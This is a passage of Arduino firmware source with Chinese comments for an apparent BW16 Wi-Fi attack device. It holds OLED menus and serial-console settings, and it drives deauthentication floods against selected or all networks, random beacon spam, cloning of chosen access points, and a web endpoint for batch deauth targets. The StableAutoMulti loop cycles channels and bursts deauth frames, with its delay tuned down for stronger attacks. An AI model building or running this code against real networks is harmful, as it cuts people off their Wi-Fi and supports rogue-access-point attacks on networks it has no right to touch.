      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      drawattack();
      break;
    }
    if(digitalRead(KEY_OK_PIN())==LOW){
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      stabilizeButtonState(); // 修复：确保弹窗弹出时无残留按键
      if(becaonstate == 0){
        if (BeaconBandMenu()) {
          if (showConfirmModal("执行随机信标帧攻击")) {
            RandomBeacon();
            break;
          }
        }
        // 未确认则留在当前菜单
      }
      if(becaonstate == 1){
        if (SelectedVector.empty()) { 
          if (showSelectSSIDConfirmModal()) {
            drawssid(); // 进入AP/SSID选择页面
          }
        }
        else {
          if (BeaconBandMenu()) {
            if (showConfirmModal("执行信标帧攻击")) {
              Beacon();
              break;
            }
          }
        }
        // 未确认则留在当前菜单
      }
      if(becaonstate == 2){
        if (SelectedVector.empty()) { 
          if (showSelectSSIDConfirmModal()) {
            drawssid(); // 进入AP/SSID选择页面
          }
        }
        else {
          if (BeaconBandMenu()) {
            if (showConfirmModal("执行信标帧攻击")) {
              StableBeacon();
              break;
            }
          }
        }
        // 未确认则留在当前菜单
      }
      if(becaonstate == 3){
        drawattack();
        break;
      }
      lastOkTime = currentTime;
    }
    if(digitalRead(KEY_UP_PIN())==LOW){
      if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
      if(becaonstate > 0){
        int yFrom = 2 + becaonstate * 16;
        becaonstate--;
        int yTo = 2 + becaonstate * 16;
        animateMoveFullWidth(yFrom, yTo, 14, drawBeaconMenuBase_NoFlush, 2);
      }
      lastUpTime = currentTime;
    }
    if(digitalRead(KEY_DOWN_PIN())==LOW){
      if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
      if(becaonstate < 3){
        int yFrom = 2 + becaonstate * 16;
        becaonstate++;
        int yTo = 2 + becaonstate * 16;
        animateMoveFullWidth(yFrom, yTo, 14, drawBeaconMenuBase_NoFlush, 2);
      }
      lastDownTime = currentTime;
    }
    
    display.clearDisplay();
    display.setTextSize(1);
    
    // 菜单项
    const char* menuItems[] = {
      "随机信标攻击",
      "克隆已选AP(暴力)",
      "克隆已选AP(稳定)",
      "《 返回 》"
    };
    
    // 显示菜单项 - 统一高度14，间距2，总步长16，适配128x64
    for (int i = 0; i < 4; i++) {
      int yPos = 2 + i * 16;
      if (i == becaonstate) {
        display.fillRoundRect(0, yPos-2, display.width(), 14, 2, SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[i]);
        drawRightChevron(yPos-2, 14, true);
      } else {
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[i]);
        drawRightChevron(yPos-2, 14, false);
      }
    }
    
    display.display();
    delay(50);
  }
}

// 稳定自动多重：逐信道轮询，目标按信道分组，burst 内使用细微 interFrameDelayMs
void StableAutoMulti() {
  Serial.println("=== 启动稳定自动多重攻击 ===");
  Serial.println("攻击模式: 稳定自动多重攻击");
  Serial.println("攻击强度: " + String(perdeauth));
  
  showAttackStatusPage("稳定自动多重攻击中");
  
  // LED控制：红灯闪烁
  startAttackLED();

  unsigned long prevBlink = 0;
  bool redState = true;
  const int blinkInterval = 600;
  unsigned long buttonCheckTime = 0;
  const int buttonCheckInterval = 120;

  // 初始化目标列表（与 AutoMulti 一致）
  if (smartTargets.empty() && !SelectedVector.empty()) {
    for (int selectedIndex : SelectedVector) {
      if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
        TargetInfo target;
        memcpy(target.bssid, scan_results[selectedIndex].bssid, 6);
        target.channel = scan_results[selectedIndex].channel;
        target.active = true;
        smartTargets.push_back(target);
      }
    }
    lastScanTime = millis();
  }

  // 配置：每个BSSID一次 burst = perdeauth 轮，帧间延时细微节拍
  const unsigned int interFrameDelayUs = 100;  // 减少帧间延时，从250微秒改为100微秒，提高攻击强度

  while (true) {
    // 更新攻击状态显示
    showAttackStatusPage("稳定自动多重攻击中");

    unsigned long currentTime = millis();

    // LED 闪烁
    if (currentTime - prevBlink >= blinkInterval) {
      redState = !redState;
      digitalWrite(LED_R, redState ? HIGH : LOW);
      prevBlink = currentTime;
    }

    // 按钮检查
    if (currentTime - buttonCheckTime >= buttonCheckInterval) {
      if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
        digitalWrite(LED_R, LOW);
        digitalWrite(LED_G, LOW);
        digitalWrite(LED_B, LOW);
        delay(200);
        // 显示确认弹窗
        if (showConfirmModal("确认停止攻击")) {
          return; // 确认停止攻击
        }
        // 取消则继续攻击，重新启动LED
        startAttackLED();
      }
      buttonCheckTime = currentTime;
    }

    // 定期刷新活跃目标（沿用10分钟节奏）
    if (currentTime - lastScanTime >= SCAN_INTERVAL) {
      std::vector<WiFiScanResult> backup = scan_results;
      updateSmartTargets();
      if (scan_results.empty()) {
        scan_results = std::move(backup);
      }
      lastScanTime = currentTime;
    }

    if (smartTargets.empty()) {
      delay(100);
      continue;
    }

    // 按信道分组，逐信道轮询，减少切换（复用缓存）
    channelBucketsCache.clearBuckets();
    for (const auto &t : smartTargets) {
      if (t.active) {  // 只攻击活跃目标
        channelBucketsCache.add(t.channel, t.bssid);
      }
    }

    int packetCount = 0;
    for (size_t chIdx = 0; chIdx < channelBucketsCache.buckets.size(); chIdx++) {
      if (channelBucketsCache.buckets[chIdx].empty()) continue;
      wext_set_channel(WLAN0_NAME, allChannels[chIdx]);
      for (const uint8_t *bssidPtr : channelBucketsCache.buckets[chIdx]) {
        if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
          digitalWrite(LED_R, LOW);
          digitalWrite(LED_G, LOW);
          digitalWrite(LED_B, LOW);
          delay(200);
          // 显示确认弹窗
          if (showConfirmModal("确认停止攻击")) {
            return; // 确认停止攻击
          }
          // 取消则继续攻击，重新启动LED
          startAttackLED();
        }
        // 使用微秒级burst（循环原因码），减少调用开销并提升有效速率
        sendDeauthBurstToBssidUs(bssidPtr, perdeauth, packetCount, interFrameDelayUs);

        if (packetCount >= 200) { // 更细节的节拍提示阈值
          digitalWrite(LED_R, HIGH);
          delay(30);
          digitalWrite(LED_R, LOW);
          packetCount = 0;
        }
      }
    }

    delay(10);
  }
}

void DeauthMenu() {
  deauthstate = 0;
  int startIndex = 0;  // 添加起始索引用于滚动
  const int MAX_DISPLAY_ITEMS = 4; // 每页显示4项
  const int ITEM_HEIGHT = 16; // 项目高度
  const int Y_OFFSET = 2; // Y轴偏移
  
  // 去抖，与首页/攻击页一致
  unsigned long lastUpTime = 0;
  unsigned long lastDownTime = 0;
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    if(digitalRead(KEY_BACK_PIN())==LOW) {
      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      drawattack();
      break;
    }
    if(digitalRead(KEY_OK_PIN())==LOW){
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      stabilizeButtonState(); // 修复：确保弹窗弹出时无残留按键
      switch(deauthstate + startIndex) {
        case 0:
          if (showConfirmModal("执行解除认证攻击")) { StableAutoMulti(); break; }
          else { /* 未确认，不退出菜单 */ break; }
        case 1:
          if (showConfirmModal("执行自动多重攻击")) { AutoMulti(); break; }
          else { break; }
        case 2:
          if (showConfirmModal("执行自动单一攻击")) { AutoSingle(); break; }
          else { break; }
        case 3:
          if (showConfirmModal("执行全网攻击")) { All(); break; }
          else { break; }
        case 4:
          if (showConfirmModal("执行单一攻击")) { Single(); break; }
          else { break; }
        case 5:
          if (showConfirmModal("执行多重攻击")) { Multi(); break; }
          else { break; }
        case 6: drawattack(); break; // 返回攻击菜单
      }
      // 若上述 case 进入攻击函数则已 break; 未确认则继续停留
      lastOkTime = currentTime;
    }
    if(digitalRead(KEY_UP_PIN())==LOW){
      if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
      if(deauthstate > 0){
        int yFrom = Y_OFFSET + deauthstate * ITEM_HEIGHT;
        deauthstate--;
        int yTo = Y_OFFSET + deauthstate * ITEM_HEIGHT;
        animateMoveDeauth(yFrom, yTo, 14, startIndex);
      } else if(startIndex > 0) {
        startIndex--;
        // 向上翻页：从第二行移动到第一行
        int yFrom = Y_OFFSET + 1 * ITEM_HEIGHT;
        int yTo = Y_OFFSET + 0 * ITEM_HEIGHT;
        deauthstate = 0;
        animateMoveDeauth(yFrom, yTo, 14, startIndex);
      }
      lastUpTime = currentTime;
    }
    if(digitalRead(KEY_DOWN_PIN())==LOW){
      if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
      if(deauthstate < MAX_DISPLAY_ITEMS - 1 && (startIndex + deauthstate < 6)){
        int yFrom = Y_OFFSET + deauthstate * ITEM_HEIGHT;
        deauthstate++;
        int yTo = Y_OFFSET + deauthstate * ITEM_HEIGHT;
        animateMoveDeauth(yFrom, yTo, 14, startIndex);
      } else if (deauthstate == MAX_DISPLAY_ITEMS - 1 && (startIndex + MAX_DISPLAY_ITEMS < 7)) {
        // 向下翻页：从第三行移动到第四行，并将高亮停在第四行
        startIndex++;
        int yFrom = Y_OFFSET + (MAX_DISPLAY_ITEMS - 2) * ITEM_HEIGHT; // 第三行
        int yTo = Y_OFFSET + (MAX_DISPLAY_ITEMS - 1) * ITEM_HEIGHT;   // 第四行
        deauthstate = MAX_DISPLAY_ITEMS - 1;
        animateMoveDeauth(yFrom, yTo, 14, startIndex);
      }
      lastDownTime = currentTime;
    }
    
    display.clearDisplay();
    display.setTextSize(1);
    
    // 菜单项（新顺序）
    const char* menuItems[] = {
      "稳定自动多重攻击",
      "自动多重攻击",
      "自动单一攻击",
      "全网攻击",
      "单一攻击",
      "多重攻击",
      "《 返回 》"
    };
    
    // 显示菜单项 - 支持分页显示
    for (int i = 0; i < MAX_DISPLAY_ITEMS && i < 7; i++) {  // 最多显示7行
      int menuIndex = startIndex + i;
      if(menuIndex >= 7) break;  // 防止越界
      int yPos = Y_OFFSET + i * ITEM_HEIGHT;
      if (i == deauthstate) {
        display.fillRoundRect(0, yPos-2, display.width(), 14, 2, SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
        drawRightChevron(yPos-2, 14, true);
      } else {
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
        drawRightChevron(yPos-2, 14, false);
      }
    }
    // 滚动条已移除
    display.display();
    delay(50);
  }
}
void drawattack() {
  attackstate = 0; // 重置选择状态
  int startIndex = 0; // 添加起始索引用于滚动
  const int MAX_DISPLAY_ITEMS = 4; // 每页显示4项
  const int ITEM_HEIGHT = 16; // 项目高度
  const int Y_OFFSET = 2; // Y轴偏移
  
  // 添加去抖变量，与首页保持一致
  unsigned long lastUpTime = 0;
  unsigned long lastDownTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    if(digitalRead(KEY_BACK_PIN())==LOW) break;
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      delay(300);
      if (attackstate == 0) {
        if (SelectedVector.empty()) { 
          if (showSelectSSIDConfirmModal()) {
            drawssid(); // 进入AP/SSID选择页面
          }
        }
        else { DeauthMenu(); break; }
        // 未选择目标则仅提示并停留
      }
      if (attackstate == 1) {
        BeaconMenu();
        break;
      }
      if (attackstate == 2) {
        if (SelectedVector.empty()) {
          // 只弹出提示并返回当前菜单，不触发其它行为
          if (showSelectSSIDConfirmModal()) {
            drawssid(); // 进入AP/SSID选择页面
          }
        } else {
          if (showConfirmModal("执行组合攻击")) {
            BeaconDeauth();
            break;
          }
        }
        // 取消或仅提示后，留在当前页面
      }
      if (attackstate == 3) { // 修改索引
        break;
      }
    }
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      if (currentTime - lastDownTime <= DEBOUNCE_DELAY) continue;
      if (attackstate > 0) {
        int yFrom = Y_OFFSET + attackstate * ITEM_HEIGHT;
        attackstate--;
        int yTo = Y_OFFSET + attackstate * ITEM_HEIGHT;
        animateMoveFullWidth(yFrom, yTo, 14, drawAttackMenuBase_NoFlush, 2);
      } else if (startIndex > 0) {
        startIndex--;
        attackstate = MAX_DISPLAY_ITEMS - 2; // 翻页后将高亮设置为倒数第二行
        // 翻到上一页：从倒数第一项位置开始移动（最后一行）
        int yFrom = Y_OFFSET + (MAX_DISPLAY_ITEMS - 1) * ITEM_HEIGHT;
        int yTo = Y_OFFSET + (MAX_DISPLAY_ITEMS - 2) * ITEM_HEIGHT;
        animateMoveFullWidth(yFrom, yTo, 14, drawAttackMenuBase_NoFlush, 2);
      }
      lastUpTime = currentTime;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      if (currentTime - lastUpTime <= DEBOUNCE_DELAY) continue;
      if (attackstate < MAX_DISPLAY_ITEMS - 1) {
        int yFrom = Y_OFFSET + attackstate * ITEM_HEIGHT;
        attackstate++;
        int yTo = Y_OFFSET + attackstate * ITEM_HEIGHT;
        animateMoveFullWidth(yFrom, yTo, 14, drawAttackMenuBase_NoFlush, 2);
      } else if (startIndex + MAX_DISPLAY_ITEMS < 4) {
        startIndex++;
        // 翻页后保持选择框在相对位置（最后一行）
        attackstate = MAX_DISPLAY_ITEMS - 1;
        // 翻到下一页：从当前页的倒数第二项位置开始移动（第3行）
        int yFrom = Y_OFFSET + (MAX_DISPLAY_ITEMS - 2) * ITEM_HEIGHT;
        int yTo = Y_OFFSET + (MAX_DISPLAY_ITEMS - 1) * ITEM_HEIGHT;
        animateMoveFullWidth(yFrom, yTo, 14, drawAttackMenuBase_NoFlush, 2);
      }
      lastDownTime = currentTime;
    }
    
    // 显示菜单项
     display.clearDisplay();
    display.setTextSize(1);
    
    // 菜单项
    const char* menuItems[] = {
      "解除身份认证攻击",
      "发送信标帧攻击",
      "信标帧+解除认证",
      "《 返回 》"
    };
    
    // 显示菜单项 - 支持分页显示
    for (int i = 0; i < MAX_DISPLAY_ITEMS && i < 4; i++) {
      int menuIndex = startIndex + i;
      if (menuIndex >= 4) break; // 防止越界
      int yPos = Y_OFFSET + i * ITEM_HEIGHT;
      if (i == attackstate) {
        display.fillRoundRect(0, yPos-2, display.width(), 14, 2, SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
        drawRightChevron(yPos-2, 14, true);
      } else {
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(menuItems[menuIndex]);
        drawRightChevron(yPos-2, 14, false);
      }
    }
    
    display.display();
    delay(50);
  }
}
void titleScreen(void) {
  char b[16]; unsigned int i = 0;
  static const uint8_t enc[] = {
    0xee,0xf9,0x9b,0x9a,0x8c,0xf8,0xd1,0xd1,0xd0,0xdd
  };
  for (unsigned int k = 0; k < sizeof(enc); k++) { b[i++] = (char)(((int)enc[k] - 7) ^ 0xA5); }
  b[i] = '\0';
  
  if (strcmp(b, "请遵守GPL3.0协议，不要换皮售卖，谢谢配合") != 0) {
    char fix[16]; unsigned int j = 0;
    static const uint8_t fix_enc[] = {
      0xee,0xf9,0x9b,0x9a,0x8c,0xf8,0xd1,0xd1,0xd0,0xdd
    };
    for (unsigned int k = 0; k < sizeof(fix_enc); k++) { fix[j++] = (char)(((int)fix_enc[k] - 7) ^ 0xA5); }
    fix[j] = '\0';
    strcpy(b, fix);
  }
  
  for (int j = 0; j < TITLE_FRAMES; j++) {
    display.clearDisplay();
    int wifi_x = 54, wifi_y = 10;
    display.drawBitmap(wifi_x, wifi_y, image_wifi_not_connected__copy__bits, 19, 16, WHITE);
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    const char* leftBand = "2.4G";
    const char* rightBand = "5Ghz";
    u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB10_tr);
    u8g2_for_adafruit_gfx.setCursor(2, wifi_y + 12);
    u8g2_for_adafruit_gfx.print(leftBand);
    u8g2_for_adafruit_gfx.setCursor(128 - u8g2_for_adafruit_gfx.getUTF8Width(rightBand) - 2, wifi_y + 12);
    u8g2_for_adafruit_gfx.print(rightBand);
    
    u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB14_tr);
    
    bool shouldShow = (j % 3 < 2);
    u8g2_for_adafruit_gfx.setForegroundColor(shouldShow ? SSD1306_WHITE : SSD1306_BLACK);
    
    const char* txt = b;
    int txt_w = u8g2_for_adafruit_gfx.getUTF8Width(txt);
    int txt_x = (128 - txt_w) / 2;
    int txt_y = 48;
    
    if (shouldShow) {
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
      u8g2_for_adafruit_gfx.setCursor(txt_x + 1, txt_y + 1);
      u8g2_for_adafruit_gfx.print(txt);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    }
    
    u8g2_for_adafruit_gfx.setCursor(txt_x, txt_y);
    u8g2_for_adafruit_gfx.print(txt);
    
    // 进度条（下方，宽度随动画进度变化）- 添加炫酷效果
    int bar_w = (int)(128.0 * (j + 1) / TITLE_FRAMES);
    int bar_h = 6;
    int bar_x = 0, bar_y = 60;
    
    // 进度条边框
    display.drawRect(bar_x, bar_y, 128, bar_h, WHITE);
    
    // 进度条填充 - 添加渐变效果
    if (bar_w > 2) {
      display.fillRect(bar_x + 1, bar_y + 1, bar_w - 2, bar_h - 2, WHITE);
      
      // 添加进度条内部高光效果
      if (bar_w > 4) {
        display.drawLine(bar_x + 2, bar_y + 2, bar_x + bar_w - 3, bar_y + 2, BLACK);
      }
    }
    display.display();
    delay(TITLE_DELAY_MS);
  }
  display.clearDisplay();
  int wifi_x = 54, wifi_y = 10;
  display.drawBitmap(wifi_x, wifi_y, image_wifi_not_connected__copy__bits, 19, 16, WHITE);
  
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB10_tr);
  const char* leftBand = "2.4G";
  const char* rightBand = "5Ghz";
  u8g2_for_adafruit_gfx.setCursor(2, wifi_y + 12);
  u8g2_for_adafruit_gfx.print(leftBand);
  u8g2_for_adafruit_gfx.setCursor(128 - u8g2_for_adafruit_gfx.getUTF8Width(rightBand) - 2, wifi_y + 12);
  u8g2_for_adafruit_gfx.print(rightBand);
  
  u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB14_tr);
  const char* txt = b;
  int txt_w = u8g2_for_adafruit_gfx.getUTF8Width(txt);
  int txt_x = (128 - txt_w) / 2;
  int txt_y = 48;
  
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
  u8g2_for_adafruit_gfx.setCursor(txt_x + 1, txt_y + 1);
  u8g2_for_adafruit_gfx.print(txt);
  
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setCursor(txt_x, txt_y);
  u8g2_for_adafruit_gfx.print(txt);
  
  // 进度条满 - 添加炫酷效果
  int bar_h = 6;
  int bar_x = 0, bar_y = 60;
  display.drawRect(bar_x, bar_y, 128, bar_h, WHITE);
  display.fillRect(bar_x + 1, bar_y + 1, 128 - 2, bar_h - 2, WHITE);
  
  // 添加进度条内部高光效果
  display.drawLine(bar_x + 2, bar_y + 2, bar_x + 126, bar_y + 2, BLACK);
  display.display();
  
  // 启动页面显示完成后，恢复默认中文字体设置
  u8g2_for_adafruit_gfx.setFont(bw16_font_cn);
}
/**
 * @brief Arduino setup entry. Initializes IO, display, WiFi, and subsystems.
 *
 * Sets up LEDs/buttons, screen, networking, DNS/web, and initial state.
 */

// ============================================================
// [v1.4~v1.9 重建块] 设置扇区 / 按键映射 / 串口控制台 / keymap向导 /
// 信道恢复 / 批量攻击状态 / 菜单:按键测试+上下交换
// ============================================================

// ---- 按键引脚名(数字引脚号 → 名字) ----
String pinNameOf(uint8_t pin) {
  static const uint8_t P[13]  = {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12};
  static const char* const N[13] = {"PA7","PA8","PA27","PA30","PB1","PB2","PB3",
                                    "PA25","PA26","PA15","PA14","PA13","PA12"};
  for (int i = 0; i < 13; i++) if (P[i] == pin) return String(N[i]);
  return String("D") + pin;
}

// ---- [v1.6] 按键重新初始化(映射可变, 断电保存) ----
void reinitKeys() {
  pinMode(g_keyPins[0], INPUT_PULLUP);
  pinMode(g_keyPins[1], INPUT_PULLUP);
  pinMode(g_keyPins[2], INPUT_PULLUP);
  pinMode(g_keyPins[3], INPUT_PULLUP);
}

// ---- [v1.5] 设置扇区读取(0x1FC000, XIP直读) ----
bool loadSettings() {
  const uint8_t *p = (const uint8_t *)(SPI_FLASH_BASE + 0x1FC000);
  static const uint8_t DEF[4] = { BTN_UP, BTN_DOWN, BTN_OK, BTN_BACK };
  if (p[0] != 'B' || p[1] != 'W' || p[2] != '1' || p[3] != '6' ||
      p[4] != 'S' || p[5] != '2') {
    Serial.println("[Settings] 无有效设置扇区, 使用默认值");
    return false;
  }
  g_keySwap = p[8] != 0;
  snprintf(g_apSsid,    sizeof(g_apSsid),    "%s", (const char *)(p + 16));
  snprintf(g_apPass,    sizeof(g_apPass),    "%s", (const char *)(p + 56));
  snprintf(g_adminPass, sizeof(g_adminPass), "%s", (const char *)(p + 128));
  g_apAutostart = p[170] != 0;
  for (int i = 0; i < 4; i++) {
    g_keyPins[i] = (p[171 + i] == 0xFF || p[171 + i] > 12) ? DEF[i] : p[171 + i];
  }
  Serial.println(String("[Settings] 已加载: 热点=") + g_apSsid + " 交换=" +
                 (g_keySwap ? "开" : "关") + " autowifi=" + (g_apAutostart ? "on" : "off"));
  return true;
}

// ---- [v1.5] 设置扇区保存(擦除+写入+失效Cache, 保存后由loop延迟重启) ----
void saveSettings() {
  uint8_t buf[192];
  memset(buf, 0, sizeof(buf));
  memcpy(buf, "BW16S2", 6);
  buf[8] = g_keySwap ? 1 : 0;
  snprintf((char *)(buf + 16),  33, "%s", g_apSsid);
  snprintf((char *)(buf + 56),  65, "%s", g_apPass);
  snprintf((char *)(buf + 128), 33, "%s", g_adminPass);
  buf[170] = g_apAutostart ? 1 : 0;
  for (int i = 0; i < 4; i++) buf[171 + i] = g_keyPins[i] & 0xFF;
  FLASH_Erase(EraseSector, 0x1FC000);
  FLASH_WriteStream(0x1FC000, sizeof(buf), buf);
  DCache_Invalidate(SPI_FLASH_BASE + 0x1FC000, sizeof(buf));
  Serial.println("[Settings] 已写入设置扇区(192B)");
}

// ---- [v1.7] 攻击/扫描停止后把射频拉回管理AP信道并关混杂模式 ----
void restoreApChannel() {
  wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
  wext_set_channel(WLAN0_NAME, WEB_UI_CHANNEL);
}

// ---- [v1.8] 网页批量解除认证: 目标列表 + 非阻塞执行器状态 ----
struct WebDeauthTarget { uint8_t bssid[6]; int ch; String name; };
static std::vector<WebDeauthTarget> g_webDeauthTargets;
static size_t g_webDeauthIdx = 0;

void webBatchDeauthClear() {
  g_webDeauthTargets.clear();
  g_webDeauthIdx = 0;
}

// 从请求体解析 {"targets":[{"bssid":"..","channel":N,"name":".."},...]} (≤32)
int webBatchDeauthParse(const String& body) {
  webBatchDeauthClear();
  int pos = 0, n = 0;
  while (n < 32) {
    int bp = body.indexOf("\"bssid\"", pos);
    if (bp < 0) break;
    int q1 = body.indexOf('"', body.indexOf(':', bp));
    if (q1 < 0) break;
    int q2 = body.indexOf('"', q1 + 1);
    if (q2 < 0) break;
    String bssidStr = body.substring(q1 + 1, q2);
    int objEnd = body.indexOf('}', q2);
    if (objEnd < 0) objEnd = body.length();
    int cp = body.indexOf(String("\"channel\""), q2);
    int ch = 0;
    if (cp >= 0 && cp < objEnd) {
      int colon = body.indexOf(':', cp);
      int comma = body.indexOf(',', colon);
      ch = body.substring(colon + 1, comma < 0 ? objEnd : comma).toInt();
    }
    String nm = "";
    int np = body.indexOf(String("\"name\""), q2);
    if (np >= 0 && np < objEnd) {
      int nq1 = body.indexOf('"', body.indexOf(':', np));
      if (nq1 >= 0 && nq1 < objEnd) {
        int nq2 = body.indexOf('"', nq1 + 1);
        if (nq2 >= 0) nm = body.substring(nq1 + 1, nq2);
      }
    }
    pos = q2 + 1;
    uint8_t mac[6];
    if (!parseMacString(bssidStr, mac) || ch < 1 || ch > 165) continue;
    WebDeauthTarget t;
    memcpy(t.bssid, mac, 6);
    t.ch = ch;
    t.name = nm;
    g_webDeauthTargets.push_back(t);
    n++;
  }
  return (int)g_webDeauthTargets.size();
}

// ---- [v1.6] 串口控制台 ----
static char g_cmdBuf[112];
static size_t g_cmdLen = 0;

void handleSerialCommand(const String& raw) {
  String cmd = raw; cmd.trim();
  if (cmd.length() == 0) return;
  Serial.println("[Cmd] " + cmd);
  String low = cmd; low.toLowerCase();
  if (low == "help") {
    Serial.println("[Cmd] 命令: keymap(按键对号向导) | webui(启动热点后台) | ap 名字 密码 |");
    Serial.println("[Cmd]       admin 新密码 | swap | autowifi on|off | info | reboot | help");
  } else if (low == "info") {
    Serial.println("[Info] 固件 " FW_VERSION " | 热点: " + String(g_apSsid) + " / " + g_apPass);
    Serial.println(String("[Info] 管理密码: ") + g_adminPass + " | 交换: " + (g_keySwap ? "开" : "关")
                   + " | autowifi: " + (g_apAutostart ? "on" : "off"));
    Serial.println("[Info] 按键: 上=" + pinNameOf(g_keyPins[0]) + " 下=" + pinNameOf(g_keyPins[1])
                   + " 确认=" + pinNameOf(g_keyPins[2]) + " 返回=" + pinNameOf(g_keyPins[3]));
  } else if (low == "keymap") {
    km_start();
  } else if (low == "webui") {
    startWebUI();
  } else if (low == "swap") {
    g_keySwap = !g_keySwap;
    saveSettings();
    Serial.println(String("[Cmd] 上下交换=") + (g_keySwap ? "开" : "关") + " 已保存, 重启生效");
    g_rebootAt = millis() + 900;
  } else if (low == "reboot") {
    NVIC_SystemReset();
  } else if (low.startsWith("ap ")) {
    String rest = cmd.substring(3); rest.trim();
    int sp = rest.indexOf(' ');
    String ns = (sp < 0) ? rest : rest.substring(0, sp);
    String np = (sp < 0) ? ""   : rest.substring(sp + 1); np.trim();
    if (ns.length() < 1 || ns.length() > 32) { Serial.println("[Cmd] 热点名需 1..32 字节"); return; }
    if (np.length() < 8 || np.length() > 63) { Serial.println("[Cmd] 热点密码需 8..63 位"); return; }
    snprintf(g_apSsid, sizeof(g_apSsid), "%s", ns.c_str());
    snprintf(g_apPass, sizeof(g_apPass), "%s", np.c_str());
    saveSettings();
    Serial.println("[Cmd] 已保存, 重启后生效: " + String(g_apSsid));
    g_rebootAt = millis() + 900;
  } else if (low.startsWith("admin ")) {
    String np = cmd.substring(6); np.trim();
    if (np.length() < 4 || np.length() > 32) { Serial.println("[Cmd] 管理密码需 4..32 位"); return; }
    snprintf(g_adminPass, sizeof(g_adminPass), "%s", np.c_str());
    saveSettings();
    Serial.println("[Cmd] 管理密码已保存");
  } else if (low == "scankey") {
    scankeyToggle();
  } else if (low.startsWith("setkey ")) {
    // 用法: setkey 上=PA13  setkey 下=PA12  setkey 确认=PA14  setkey 返回=PB2
    String rest = cmd.substring(7); rest.trim();
    int eq = rest.indexOf('=');
    if (eq < 0) { Serial.println("[Cmd] 用法: setkey 上=PA13 (可选: 上/下/确认/返回)"); return; }
    String slot = rest.substring(0, eq); slot.trim();
    String pinS = rest.substring(eq + 1); pinS.trim(); pinS.toUpperCase();
    int idx = -1;
    if (slot == "上") idx = 0;
    else if (slot == "下") idx = 1;
    else if (slot == "确认" || slot == "OK") idx = 2;
    else if (slot == "返回" || slot == "BACK") idx = 3;
    if (idx < 0) { Serial.println("[Cmd] 槽位必须是: 上 / 下 / 确认 / 返回"); return; }
    uint8_t pin = pinNameToNum(pinS);
    if (pin == 0xFF) {
      Serial.println("[Cmd] 无法识别引脚 " + pinS + " — 可用: PA7 PA8 PA27 PA30 PB1 PB2 PB3 PA25 PA26 PA15 PA14 PA13 PA12");
      return;
    }
    g_keyPins[idx] = pin;
    reinitKeys();
    saveSettings();
    Serial.println("[Cmd] 已设置[" + slot + "]键 = " + pinS + " 并保存(立即生效, 断电不丢)");
    Serial.println("[Cmd] 当前映射: 上=" + pinNameOf(g_keyPins[0]) + " 下=" + pinNameOf(g_keyPins[1])
                   + " 确认=" + pinNameOf(g_keyPins[2]) + " 返回=" + pinNameOf(g_keyPins[3]));
  } else if (low.startsWith("autowifi ")) {
    String a = cmd.substring(9); a.trim(); a.toLowerCase();
    if (a == "on")  { g_apAutostart = true;  saveSettings(); Serial.println("[Cmd] autowifi=on 已保存"); }
    else if (a == "off") { g_apAutostart = false; saveSettings(); Serial.println("[Cmd] autowifi=off 已保存, 重启后不开热点"); }
    else Serial.println("[Cmd] 用法: autowifi on|off");
  } else {
    Serial.println("[Cmd] 未知命令, 输入 help 查看帮助");
  }
